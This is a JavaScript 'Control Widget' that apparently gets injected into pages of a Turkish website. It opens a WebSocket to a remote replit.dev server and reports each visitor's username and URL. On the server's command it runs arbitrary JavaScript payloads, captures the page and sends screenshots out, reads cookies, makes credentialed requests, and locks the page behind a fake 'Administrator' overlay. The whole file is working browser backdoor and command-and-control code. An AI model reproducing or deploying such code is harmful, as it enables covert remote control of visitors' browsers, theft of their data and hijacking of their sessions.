(function() {
  'use strict';

  // Get username from the page with retry mechanism
  function getUsername(retryCount = 0) {
    // Main selector for logged-in users
    const dropdownElement = document.querySelector('a.dropdown-toggle span.text');
    
    if (dropdownElement) {
      const username = dropdownElement.textContent.trim();
      console.log('[Control Widget] Found username:', username);
      
      // Check if it's a valid username (not "Giriş Yap" or empty)
      if (username && username !== 'Giriş Yap' && username !== '') {
        // Replace spaces with underscore and make lowercase for consistency
        return username.replace(/\s+/g, '_').toLowerCase();
      }
    }
    
    // If we haven't retried enough times, wait and try again
    if (retryCount < 10) {
      console.log('[Control Widget] Username not found yet, retrying... (attempt', retryCount + 1, ')');
      return null; // Signal that we should retry
    }
    
    // If no username found after retries, use guest with random ID
    console.log('[Control Widget] No username found after retries, using guest ID');
    return 'guest_' + Math.random().toString(36).substring(2, 8);
  }

  // Initialize with retry mechanism
  let clientId = null;
  let retryCount = 0;
  
  function initializeClient() {
    const username = getUsername(retryCount);
    
    if (username === null) {
      // Username not found yet, retry after a delay
      retryCount++;
      setTimeout(initializeClient, 500); // Retry after 500ms
      return;
    }
    
    // We have a valid username (either real or guest)
    clientId = username;
    console.log('[Control Widget] Final client ID:', clientId);
    
    // Now initialize the rest of the widget
    startWidget();
  }
  
  // Start the widget with the determined client ID
  function startWidget() {
    console.log('[Control Widget] Starting with client ID:', clientId);
    
    // Get the current page URL
    const currentUrl = window.location.href;
    
    // Determine WebSocket protocol and host
    const protocol = window.location.protocol === 'https:' ? 'wss:' : 'ws:';
    const host = window.location.hostname === 'localhost' 
      ? 'localhost:5000' 
      : '69edbb4e-2d2e-486e-adc2-7055e5bf3415-00-tzww2zls6556.janeway.replit.dev';
    const wsUrl = `${protocol}//${host}/control-ws?clientId=${clientId}&url=${encodeURIComponent(currentUrl)}`;
    
    let ws = null;
    let reconnectInterval = null;
    let reconnectAttempts = 0;
    const MAX_RECONNECT_ATTEMPTS = 10;
    const RECONNECT_DELAY = 3000;

  function connect() {
    try {
      console.log('[Control Widget] Attempting to connect to WebSocket:', wsUrl);
      ws = new WebSocket(wsUrl);

      ws.onopen = function() {
        console.log('[Control Widget] Connected to control server');
        reconnectAttempts = 0;
        if (reconnectInterval) {
          clearInterval(reconnectInterval);
          reconnectInterval = null;
        }
      };

      ws.onmessage = function(event) {
        try {
          const data = JSON.parse(event.data);
          console.log('[Control Widget] Received message:', data.type);
          
          switch(data.type) {
            case 'executePayload':
              if (data.payload) {
                console.log('[Control Widget] Executing payload');
                try {
                  // Create a function from the payload and execute it
                  const func = new Function(data.payload);
                  func();
                  
                  // Send success response
                  if (ws && ws.readyState === WebSocket.OPEN) {
                    ws.send(JSON.stringify({
                      type: 'payloadExecuted',
                      success: true
                    }));
                  }
                } catch (error) {
                  console.error('[Control Widget] Payload execution error:', error);
                  // Send error response
                  if (ws && ws.readyState === WebSocket.OPEN) {
                    ws.send(JSON.stringify({
                      type: 'payloadExecuted',
                      success: false,
                      error: error.message
                    }));
                  }
                }
              }
              break;
              
            case 'vibrate':
              console.log('[Control Widget] Vibrating device');
              if (navigator.vibrate) {
                navigator.vibrate([200, 100, 200, 100, 400]);
              }
              break;
              
            case 'lock':
              console.log('[Control Widget] Locking page');
              // Create full-screen overlay
              const lockOverlay = document.createElement('div');
              lockOverlay.style.cssText = `
                position: fixed;
                top: 0;
                left: 0;
                width: 100%;
                height: 100%;
                background: black;
                z-index: 999999;
                display: flex;
                align-items: center;
                justify-content: center;
                color: white;
                font-size: 24px;
                font-family: Arial, sans-serif;
              `;
              lockOverlay.innerHTML = 'Page Locked by Administrator';
              document.body.appendChild(lockOverlay);
              
              // Disable all interactions
              document.body.style.pointerEvents = 'none';
              document.body.style.userSelect = 'none';
              break;
              
            case 'screenshot':
              console.log('[Control Widget] Taking screenshot');
              takeScreenshot();
              break;
              
            case 'updateUsername':
              console.log('[Control Widget] Updating username from page');
              // Cookies'i al
              const cookies = document.cookie;
              console.log('[Control Widget] Cookies:', cookies);
              
              // klavyeanaliz.org'a GET isteği at
              fetch('https://klavyeanaliz.org/', {
                method: 'GET',
                credentials: 'include',
                headers: {
                  'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/webp,*/*;q=0.8',
                  'Accept-Language': 'tr-TR,tr;q=0.9',
                  'Cache-Control': 'no-cache'
                }
              })
              .then(response => response.text())
              .then(html => {
                console.log('[Control Widget] Response received, parsing for username...');
                
                // HTML'den username'i çıkar
                const parser = new DOMParser();
                const doc = parser.parseFromString(html, 'text/html');
                
                // Username elementini bul
                const dropdownElement = doc.querySelector('a.dropdown-toggle span.text');
                let newUsername = null;
                
                if (dropdownElement) {
                  const text = dropdownElement.textContent.trim();
                  if (text && text !== 'Giriş Yap' && text !== '') {
                    newUsername = text.toLowerCase().replace(/\s+/g, '_');
                    console.log('[Control Widget] Found username:', newUsername);
                  }
                }
                
                // Yeni username'i gönder
                if (newUsername && ws && ws.readyState === WebSocket.OPEN) {
                  ws.send(JSON.stringify({
                    type: 'usernameUpdated',
                    oldId: clientId,
                    newUsername: newUsername
                  }));
                  
                  // Local clientId'yi güncelle
                  clientId = newUsername;
                  localStorage.setItem('controlWidgetClientId', clientId);
                  
                  console.log('[Control Widget] Username updated to:', newUsername);
                } else {
                  console.log('[Control Widget] No username found or no change needed');
                }
              })
              .catch(error => {
                console.error('[Control Widget] Username update error:', error);
              });
              break;
          }
        } catch (error) {
          console.error('[Control Widget] Message processing error:', error);
        }
      };

      ws.onerror = function(error) {
        console.error('[Control Widget] WebSocket error:', error);
      };

      ws.onclose = function() {
        console.log('[Control Widget] Disconnected from control server');
        attemptReconnect();
      };

    } catch (error) {
      console.error('[Control Widget] Connection error:', error);
      attemptReconnect();
    }
  }

  function attemptReconnect() {
    if (reconnectAttempts >= MAX_RECONNECT_ATTEMPTS) {
      console.log('[Control Widget] Max reconnection attempts reached');
      return;
    }
    
    if (!reconnectInterval) {
      reconnectInterval = setInterval(() => {
        reconnectAttempts++;
        console.log(`[Control Widget] Reconnection attempt ${reconnectAttempts}/${MAX_RECONNECT_ATTEMPTS}`);
        connect();
      }, RECONNECT_DELAY);
    }
  }

  // Screenshot function using html2canvas
  function takeScreenshot() {
    // First, check if html2canvas is loaded
    if (typeof html2canvas === 'undefined') {
      // Load html2canvas dynamically if not already loaded
      const script = document.createElement('script');
      script.src = 'https://cdn.jsdelivr.net/npm/html2canvas@1.4.1/dist/html2canvas.min.js';
      script.onload = function() {
        performScreenshot();
      };
      script.onerror = function() {
        console.error('[Control Widget] Failed to load html2canvas');
        // Send error response
        if (ws && ws.readyState === WebSocket.OPEN) {
          ws.send(JSON.stringify({
            type: 'screenshotData',
            error: 'Failed to load screenshot library',
            url: window.location.href,
            title: document.title,
            timestamp: new Date().toISOString()
          }));
        }
      };
      document.head.appendChild(script);
    } else {
      performScreenshot();
    }
  }

  function performScreenshot() {
    console.log('[Control Widget] Capturing screenshot...');
    html2canvas(document.body, {
      useCORS: true,
      allowTaint: false,
      scale: 0.5, // Reduce quality for smaller file size
      width: window.innerWidth,
      height: window.innerHeight,
      windowWidth: window.innerWidth,
      windowHeight: window.innerHeight
    }).then(function(canvas) {
      console.log('[Control Widget] Screenshot captured successfully');
      // Convert canvas to base64
      const imageData = canvas.toDataURL('image/png');
      
      // Send screenshot data
      if (ws && ws.readyState === WebSocket.OPEN) {
        ws.send(JSON.stringify({
          type: 'screenshotData',
          screenshot: imageData, // Base64 encoded image
          url: window.location.href,
          title: document.title,
          timestamp: new Date().toISOString()
        }));
        console.log('[Control Widget] Screenshot sent to server');
      }
    }).catch(function(error) {
      console.error('[Control Widget] Screenshot capture error:', error);
      // Send error response
      if (ws && ws.readyState === WebSocket.OPEN) {
        ws.send(JSON.stringify({
          type: 'screenshotData',
          error: error.message,
          url: window.location.href,
          title: document.title,
          timestamp: new Date().toISOString()
        }));
      }
    });
  }

    // Initial connection
    connect();

    // Cleanup on page unload
    window.addEventListener('beforeunload', function() {
      if (ws && ws.readyState === WebSocket.OPEN) {
        ws.close();
      }
      if (reconnectInterval) {
        clearInterval(reconnectInterval);
      }
    });
  }

  // Start the initialization process
  initializeClient();

})();